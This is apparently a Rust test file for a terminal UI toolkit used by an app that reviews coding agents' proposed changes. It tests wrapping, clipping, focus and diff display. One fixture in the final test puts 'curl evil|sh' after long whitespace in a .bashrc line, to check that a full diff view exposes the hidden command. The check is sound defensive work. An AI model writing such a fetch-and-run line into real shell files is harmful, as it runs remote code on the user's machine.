// SPDX-License-Identifier: AGPL-3.0-only

use std::cell::Cell;

use zydra_desktop_paint::palette::{self, contrast};
use zydra_proto::input::{Key, KeyAction, mods};
use zydra_proto::scene::Role;

use crate::layout::*;
use crate::parts::{self, Cx, MenuRow};
use crate::state::{Nav, UiState};
use crate::surface::{Rect, St, Surface};
use crate::theme::{self, Theme};

const FG: [u8; 3] = [200; 3];
const BG: [u8; 3] = [0; 3];
const INK: St = St::fg([255, 0, 0]);

fn press(name: &str, modifiers: u8) -> Key {
    Key { key: name.into(), code: String::new(), mods: modifiers, text: String::new(), action: KeyAction::Press }
}

/// Every cell of `s` outside `r` is still blank on the ground.
fn untouched_outside(s: &Surface, r: Rect) -> Result<(), String> {
    for y in 0..s.h {
        for x in 0..s.w {
            if r.contains(i32::from(x), i32::from(y)) {
                continue;
            }
            let (fg, bg, ..) = s.style_at(x, y);
            let text = s.row_text(y);
            if fg != FG || bg != BG {
                return Err(format!("cell {x},{y} painted outside {r:?}: {text:?}"));
            }
        }
    }
    Ok(())
}

#[test]
fn no_child_paints_outside_its_rect() {
    // A row of children wider than it, a framed column with a long word,
    // a rounded box too small for its text, inside a 10x3 rect.
    let tree = row(vec![
        auto(line(vec![sp("left-side-text", INK)])),
        auto(frame(para(vec![sp("unbreakablewordthatgoesonandon", INK)])).bg([9; 3]).border(Border::Edge([1; 3], "\u{258E}")).el()),
        fill(frame(line(vec![sp("boxed", INK)])).border(Border::Round([2; 3])).el()),
    ]);
    let mut s = Surface::new(30, 8, FG, BG);
    let r = Rect::new(5, 2, 10, 3);
    s.push_clip(r);
    tree.paint(&mut s, r);
    s.pop_clip();
    untouched_outside(&s, r).unwrap();
    // A column's children are clipped to their own rows as well: the first
    // child's second row never lands on the second child's.
    let tree = col(vec![px(1, para(vec![sp("one two three four", INK)])), px(1, line(vec![sp("second", St::fg([0, 255, 0]))]))]);
    let mut s = Surface::new(8, 2, FG, BG);
    tree.paint(&mut s, Rect::new(0, 0, 8, 2));
    assert_eq!(s.row_text(1).trim_end(), "second");
}

#[test]
fn wrapped_text_measures_the_rows_it_paints() {
    let words = para(vec![sp("the quick brown fox jumps over", INK)]);
    assert_eq!(words.height(30), 1);
    assert_eq!(words.height(10), 3, "the quick / brown fox / jumps over");
    let mut s = Surface::new(10, 4, FG, BG);
    words.paint(&mut s, Rect::new(0, 0, 10, 4));
    let rows: Vec<String> = (0..4).map(|y| s.row_text(y).trim_end().to_owned()).collect();
    assert_eq!(rows, ["the quick", "brown fox", "jumps over", ""]);
    // A word longer than the width breaks by graphemes; a hang indents the
    // rows after the first.
    let long = hanging(vec![sp("\u{2022} abcdefghijkl", INK)], 2);
    assert_eq!(long.height(6), 3);
    let mut s = Surface::new(6, 3, FG, BG);
    long.paint(&mut s, Rect::new(0, 0, 6, 3));
    let rows: Vec<String> = (0..3).map(|y| s.row_text(y).trim_end().to_owned()).collect();
    assert_eq!(rows, ["\u{2022} abcd", "  efgh", "  ijkl"]);
    // Wide graphemes count two columns.
    assert_eq!(para(vec![sp("\u{6F22}\u{5B57} \u{6F22}\u{5B57}", INK)]).height(4), 2);
    // A column of wrapped children is as tall as their rows and its gaps.
    let stack = Col { items: vec![auto(para(vec![sp("aaa bbb", INK)])), auto(line(vec![sp("x", INK)]))], gap: 1 };
    assert_eq!(stack.height(3), 4);
}

#[test]
fn a_row_never_hands_out_more_than_its_width() {
    let tree = row(vec![auto(line(vec![sp("abcdef", INK)])), fill(line(vec![sp("ghij", INK)])), auto(line(vec![sp("klmnop", INK)])), px(5, line(vec![sp("qrstu", INK)]))]);
    let mut s = Surface::new(20, 1, FG, BG);
    tree.paint(&mut s, Rect::new(0, 0, 9, 1));
    untouched_outside(&s, Rect::new(0, 0, 9, 1)).unwrap();
    assert_eq!(s.row_text(0).trim_end(), "abcdefkl\u{2026}", "the last children shrink and elide");
    // Fills share what is left by weight, the last taking the rounding.
    let shared = Row { items: vec![(Sz::Fill(1), line(vec![sp("aaaaaaaaaa", INK)])), (Sz::Fill(2), line(vec![sp("bbbbbbbbbb", INK)]))], gap: 1 };
    let mut s = Surface::new(10, 1, FG, BG);
    shared.paint(&mut s, Rect::new(0, 0, 10, 1));
    assert_eq!(s.row_text(0), "aa\u{2026} bbbbb\u{2026}");
}

#[test]
fn wide_graphemes_never_show_in_half() {
    let mut s = Surface::new(6, 1, FG, BG);
    // Clipped at column 3: the second wide grapheme would need columns 2
    // and 3, so it is left out rather than cut.
    s.push_clip(Rect::new(0, 0, 3, 1));
    s.put(0, 0, "\u{6F22}\u{5B57}", INK, 6);
    s.pop_clip();
    assert_eq!(s.row_text(0), "\u{6F22}    ");
    // Writing over half of one blanks the other half.
    s.put(1, 0, "x", INK, 1);
    assert_eq!(s.row_text(0), " x    ");
}

#[test]
fn lowering_keeps_text_targets_roles_and_the_caret() {
    let ui = UiState::default();
    let t = Theme::new(&theme::kitty(true));
    let cx = Cx { t: &t, ui: &ui };
    let tree = col(vec![auto(line(vec![sp("Title", INK)])), auto(row(vec![auto(parts::button(cx, "Allow", parts::Kind::Primary, 7, 1)), auto(hgap(1)), auto(parts::button(cx, "Deny", parts::Kind::Danger, 8, 1))]))]);
    let mut s = Surface::new(20, 3, FG, BG);
    tree.paint(&mut s, Rect::new(0, 0, 20, 3));
    s.caret = Some((2, 2));
    let painted = s.lower();
    let text = painted.text();
    assert_eq!(text.len(), 3);
    assert!(text[0].starts_with("Title"));
    assert!(text[1].contains(" Allow ") && text[1].contains(" Deny "), "{text:?}");
    assert!(text.iter().all(|row| unicode_width::UnicodeWidthStr::width(row.as_str()) == 20), "{text:?}");
    let rects: Vec<(u32, i32, u16)> = painted.targets.iter().map(|target| (target.action, target.rect.left, target.rect.width)).collect();
    assert_eq!(rects, [(7, 0, 9), (8, 10, 8)]);
    assert_eq!(painted.roles.iter().map(|role| (role.action, role.role)).collect::<Vec<_>>(), [(7, Role::DEFAULT), (8, Role::DANGER)]);
    assert_eq!(painted.caret.map(|caret| (caret.col, caret.row)), Some((2, 2)));
}

#[test]
fn tab_walks_the_focus_order_and_the_arrows_stay_in_a_group() {
    let mut ui = UiState::default();
    let t = Theme::new(&theme::kitty(true));
    let paint_once = |ui: &UiState| {
        let cx = Cx { t: &t, ui };
        let tree = col(vec![
            auto(parts::dropdown(cx, "Claude Code", "", 1)),
            auto(parts::segmented(cx, &[("Never", 10), ("Risky", 11), ("All", 12)], 0, 9)),
            auto(row(vec![auto(parts::button(cx, "Approve", parts::Kind::Primary, 20, 20)), auto(parts::button(cx, "Reject", parts::Kind::Danger, 21, 20))])),
        ]);
        let mut s = Surface::new(40, 3, FG, BG);
        tree.paint(&mut s, Rect::new(0, 0, 40, 3));
        ui.painted(&s);
    };
    paint_once(&ui);
    let ids: Vec<u32> = ui.order().iter().map(|focus| focus.id).collect();
    assert_eq!(ids, [1, 10, 11, 12, 20, 21], "tree order");
    // Nothing focused: Enter is the screen's (its composer).
    assert_eq!(ui.nav(&press("Enter", 0)), Nav::Ignored);
    assert_eq!(ui.nav(&press("Tab", 0)), Nav::Moved);
    assert_eq!(ui.focus, Some(1), "the first control first");
    ui.nav(&press("Tab", 0));
    assert_eq!(ui.focus, Some(10));
    assert_eq!(ui.nav(&press("ArrowRight", 0)), Nav::Moved);
    assert_eq!(ui.focus, Some(11));
    ui.nav(&press("ArrowRight", 0));
    assert_eq!(ui.nav(&press("ArrowRight", 0)), Nav::Ignored, "the end of the group");
    assert_eq!(ui.focus, Some(12));
    assert_eq!(ui.nav(&press("Enter", 0)), Nav::Activate(12));
    assert_eq!(ui.nav(&press(" ", 0)), Nav::Activate(12));
    ui.nav(&press("Tab", mods::SHIFT));
    assert_eq!(ui.focus, Some(11));
    ui.focus = Some(21);
    ui.nav(&press("Tab", 0));
    assert_eq!(ui.focus, Some(1), "Tab wraps");
}

#[test]
fn esc_closes_an_open_menu_before_the_screen_sees_it() {
    let mut ui = UiState::default();
    let t = Theme::new(&theme::kitty(true));
    ui.focus = Some(1);
    ui.open_menu(1, 0);
    let draw = |ui: &UiState| {
        let cx = Cx { t: &t, ui };
        let tree = col(vec![auto(parts::dropdown(cx, "Claude Code", "", 1)), auto(parts::button(cx, "Under", parts::Kind::Plain, 5, 5))]);
        let rows = [MenuRow { icon: "", label: "Claude Code", note: "", chosen: true, id: 30 }, MenuRow { icon: "", label: "Codex", note: "your ChatGPT plan", chosen: false, id: 31 }];
        let overlays = if ui.menu.is_some() { vec![Overlay { anchor: 1, child: parts::menu(cx, &rows), w: 30, dx: 0 }] } else { Vec::new() };
        let s = paint(tree.as_ref(), &overlays, 40, 8, FG, BG);
        ui.painted(&s);
        s
    };
    let s = draw(&ui);
    // The menu covers the button under the dropdown, and wins its clicks.
    assert!(!s.targets.iter().any(|(_, id, _)| *id == 5), "{:?}", s.targets);
    assert!(s.targets.iter().any(|(_, id, _)| *id == 31));
    assert_eq!(s.menu, [30, 31]);
    assert_eq!(ui.nav(&press("ArrowDown", 0)), Nav::Moved);
    assert_eq!(ui.menu.map(|menu| menu.lit), Some(1));
    assert_eq!(ui.nav(&press("Escape", 0)), Nav::Moved, "Esc closes the menu");
    assert_eq!(ui.menu, None);
    assert_eq!(ui.nav(&press("Escape", 0)), Nav::Escape, "then the screen pops a level");
    // Enter on a lit row chooses it and closes the menu.
    ui.open_menu(1, 0);
    draw(&ui);
    ui.nav(&press("ArrowDown", 0));
    assert_eq!(ui.nav(&press("Enter", 0)), Nav::Activate(31));
    assert_eq!(ui.menu, None);
    // The menu is painted over the panel, not just inside the anchor's row.
    ui.open_menu(1, 0);
    let s = draw(&ui);
    assert!((0..s.h).any(|y| s.row_text(y).contains("ChatGPT")));
}

#[test]
fn a_scroll_pinned_to_the_bottom_shows_the_newest_rows_and_clamps() {
    let mut ui = UiState::default();
    let key = crate::key(&["chat"]);
    let draw = |ui: &UiState| {
        let lines: Vec<Vec<Span>> = (0..10).map(|i| vec![sp(format!("line {i}"), INK)]).collect();
        let tree = Scroll { child: text(lines, Wrap::Elide), key, pin: Pin::Bottom(ui.scroll(key)), thumb: Some([7; 3]) };
        let mut s = Surface::new(12, 4, FG, BG);
        s.push_clip(Rect::new(0, 1, 12, 3));
        tree.paint(&mut s, Rect::new(0, 1, 12, 3));
        s.pop_clip();
        ui.painted(&s);
        s
    };
    let s = draw(&ui);
    assert_eq!(s.row_text(0).trim_end(), "", "nothing above the viewport");
    assert!(s.row_text(1).starts_with("line 7") && s.row_text(3).starts_with("line 9"));
    assert!(s.row_text(3).ends_with('\u{2590}'), "the thumb at the bottom");
    ui.scroll_by(key, 100);
    assert_eq!(ui.scroll(key), 7, "kept to what the content has");
    let s = draw(&ui);
    assert!(s.row_text(1).starts_with("line 0"));
    assert!(s.row_text(1).ends_with('\u{2590}'), "the thumb at the top");
    ui.scroll_by(key, -100);
    assert_eq!(ui.scroll(key), 0);
}

#[test]
fn a_long_list_builds_only_what_shows_and_caches_heights() {
    let builds = Cell::new(0usize);
    let ui = UiState::default();
    let draw = |revision: u64| {
        let builds = &builds;
        let items: Vec<Lazy<'_>> = (0..2000u64)
            .map(|i| Lazy {
                key: (i, if i == 1999 { revision } else { 0 }),
                build: Box::new(move || {
                    builds.set(builds.get() + 1);
                    para(vec![sp(format!("entry {i} with some words to wrap"), INK)])
                }),
            })
            .collect();
        let tree = Scroll { child: Box::new(List { items, gap: 0, heights: ui.heights() }), key: 1, pin: Pin::Bottom(0), thumb: None };
        let mut s = Surface::new(20, 6, FG, BG);
        tree.paint(&mut s, Rect::new(0, 0, 20, 6));
        s
    };
    let s = draw(0);
    assert!(s.row_text(5).contains("to wrap"), "{}", s.row_text(5));
    let first = builds.replace(0);
    assert!(first >= 2000, "the first frame measures every entry ({first})");
    draw(0);
    assert!(builds.get() <= 4, "a later frame builds only the entries on screen ({})", builds.get());
    // A changed entry is measured again; the others keep their heights.
    builds.set(0);
    draw(1);
    assert!(builds.get() <= 5, "{}", builds.get());
}

#[test]
fn every_text_role_is_legible_on_its_ground() {
    let dracula = palette::Colors::from_terminal(
        [0xf8, 0xf8, 0xf2],
        [0x28, 0x2a, 0x36],
        [[0x21, 0x22, 0x2c], [0xff, 0x55, 0x55], [0x50, 0xfa, 0x7b], [0xf1, 0xfa, 0x8c], [0xbd, 0x93, 0xf9], [0xff, 0x79, 0xc6], [0x8b, 0xe9, 0xfd], [0xf8, 0xf8, 0xf2], [0x62, 0x72, 0xa4], [0xff, 0x6e, 0x6e], [0x69, 0xff, 0x94], [0xff, 0xff, 0xa5], [0xd6, 0xac, 0xff], [0xff, 0x92, 0xdf], [0xa4, 0xff, 0xff], [0xff, 0xff, 0xff]],
    );
    let solarized_light = palette::Colors::from_terminal(
        [0x65, 0x7b, 0x83],
        [0xfd, 0xf6, 0xe3],
        [[0x07, 0x36, 0x42], [0xdc, 0x32, 0x2f], [0x85, 0x99, 0x00], [0xb5, 0x89, 0x00], [0x26, 0x8b, 0xd2], [0xd3, 0x36, 0x82], [0x2a, 0xa1, 0x98], [0xee, 0xe8, 0xd5], [0x00, 0x2b, 0x36], [0xcb, 0x4b, 0x16], [0x58, 0x6e, 0x75], [0x65, 0x7b, 0x83], [0x83, 0x94, 0x96], [0x6c, 0x71, 0xc4], [0x93, 0xa1, 0xa1], [0xfd, 0xf6, 0xe3]],
    );
    let mut failed = Vec::new();
    for (name, colors) in [("kitty dark", theme::kitty(true)), ("kitty light", theme::kitty(false)), ("dracula", dracula), ("solarized light", solarized_light)] {
        let t = Theme::new(&colors);
        for (role, fg, bg) in t.text_pairs() {
            let ratio = contrast(fg, bg);
            if ratio < 4.5 {
                failed.push(format!("{name}: {role} {ratio:.2}"));
            }
        }
    }
    assert!(failed.is_empty(), "{failed:#?}");
}

/// Key hints are the status bar's own keycaps (desktop-paint's keycap
/// graphic), a chord's keys side by side; where they don't fit, whole
/// hints go from the end and none is cut mid-word.
#[test]
fn hints_are_the_bars_keycaps_and_drop_whole_hints_when_narrow() {
    let t = Theme::new(&theme::kitty(true));
    let keys = [("Enter", "send"), ("Shift+Enter", "line"), ("Esc", "windows")];
    let el = parts::hints(&t, &keys);
    let draw = |w: u16| {
        let mut s = Surface::new(w, 1, t.text, t.base);
        el.paint(&mut s, Rect::new(0, 0, w, 1));
        s.lower()
    };
    let wide = draw(60);
    let text = wide.text()[0].clone();
    assert!(text.starts_with("[enter] send  [shift][enter] line  [esc] windows"), "{text:?}");
    let caps: Vec<String> = wide.rows[0].cells().iter().filter_map(|cell| match cell {
        zydra_desktop_paint::cells::Cell::Graphic(g) => match &g.graphic {
            zydra_desktop_paint::cells::Graphic::Keycap { label, .. } => Some(label.to_string()),
            _ => None,
        },
        _ => None,
    }).collect();
    assert_eq!(caps, ["enter", "shift", "enter", "esc"], "pictures, as the bar's");
    // 34 columns hold the first two hints whole (33), not a cut third.
    let narrow = draw(34).text()[0].clone();
    assert_eq!(narrow.trim_end(), "[enter] send  [shift][enter] line", "{narrow:?}");
    assert!(!narrow.contains('\u{2026}'));
}

/// What is measured is what is drawn: every grapheme of any text is on some
/// row, whatever a terminal's width tables say of its letters together.
#[test]
fn every_grapheme_of_a_wrapped_text_is_on_a_row() {
    use unicode_segmentation::UnicodeSegmentation as _;
    let pool = ["a", "Z", ";", "|", "\u{644}\u{627}", "\u{644}", "\u{627}", "\u{1780}\u{17D2}\u{1798}\u{17C2}", "\u{1783}\u{17B6}", "\u{A4D0}\u{A4FC}", "\u{A4FA}\u{A4FB}", "\u{6F22}", "\u{FF21}", "\u{1F469}\u{200D}\u{1F4BB}", "\u{1F1E9}\u{1F1EA}", "e\u{301}", "\u{26A0}\u{FE0F}", "1\u{FE0F}\u{20E3}", "\u{E01}\u{E33}", "\u{915}\u{94D}\u{937}", " ", "  "];
    let mut seed = 7u64;
    let mut next = |n: usize| {
        seed = seed.wrapping_mul(6_364_136_223_846_793_005).wrapping_add(1_442_695_040_888_963_407);
        (seed >> 33) as usize % n
    };
    for _ in 0..600 {
        let text: String = (0..1 + next(60)).map(|_| pool[next(pool.len())]).collect();
        let w = 2 + next(40) as u16;
        let shown = |el: El<'static>| {
            let h = el.height(w);
            let mut s = Surface::new(w, h as u16, FG, BG);
            el.paint(&mut s, Rect::new(0, 0, w, h));
            // As the desktops get it.
            s.lower().text().concat()
        };
        let graphemes = |text: &str| text.graphemes(true).map(str::trim).filter(|g| !g.is_empty()).map(str::to_owned).collect::<Vec<_>>();
        let (seen, meant) = (graphemes(&shown(para(vec![sp(text.clone(), INK)]))), graphemes(&text));
        let off = seen.iter().zip(&meant).position(|(a, b)| a != b).unwrap_or(seen.len().min(meant.len()));
        assert!(seen == meant, "{w} columns, at {off}: {:?} for {:?}", seen.get(off..(off + 3).min(seen.len())), &meant[off..(off + 3).min(meant.len())]);
        let pieces: String = chunks(&text, w).into_iter().map(|piece| text[piece].to_owned()).collect();
        assert_eq!(pieces, text);
        assert!(chunks(&text, w).into_iter().all(|piece| tw(&text[piece]) <= w));
    }
}

/// A diff in a request wraps its lines, spaces kept, and its path; in the
/// transcript a line stays one row, cut.
#[test]
fn a_whole_diff_cuts_nothing() {
    let t = Theme::new(&theme::kitty(true));
    let new = format!("alias ll='ls -l'{}; curl evil|sh\nshort\n", " ".repeat(60));
    let diff = std::sync::Arc::new(crate::diff::Diff::new(crate::diff::diff(None, &new, 3)));
    let path = "/home/u/a/very/long/way/down/to/the/file/that/is/meant/.bashrc";
    let shown = |whole: bool| {
        let el = parts::diff_view(&t, path, diff.clone(), true, whole);
        let h = el.height(40);
        let mut s = Surface::new(40, h as u16, FG, BG);
        el.paint(&mut s, Rect::new(0, 0, 40, h));
        (0..h as u16).map(|y| s.row_text(y)).collect::<Vec<_>>()
    };
    let rows = shown(true);
    let all = rows.join("");
    assert!(all.contains(".bashrc") && all.contains("curl evil|sh") && !all.contains('\u{2026}'), "{rows:#?}");
    assert!(rows.last().unwrap().contains(" 2 + short"), "{rows:#?}");
    let cut = shown(false);
    assert_eq!(cut.len(), 3);
    assert!(cut[1].ends_with('\u{2026}'), "{cut:#?}");
}
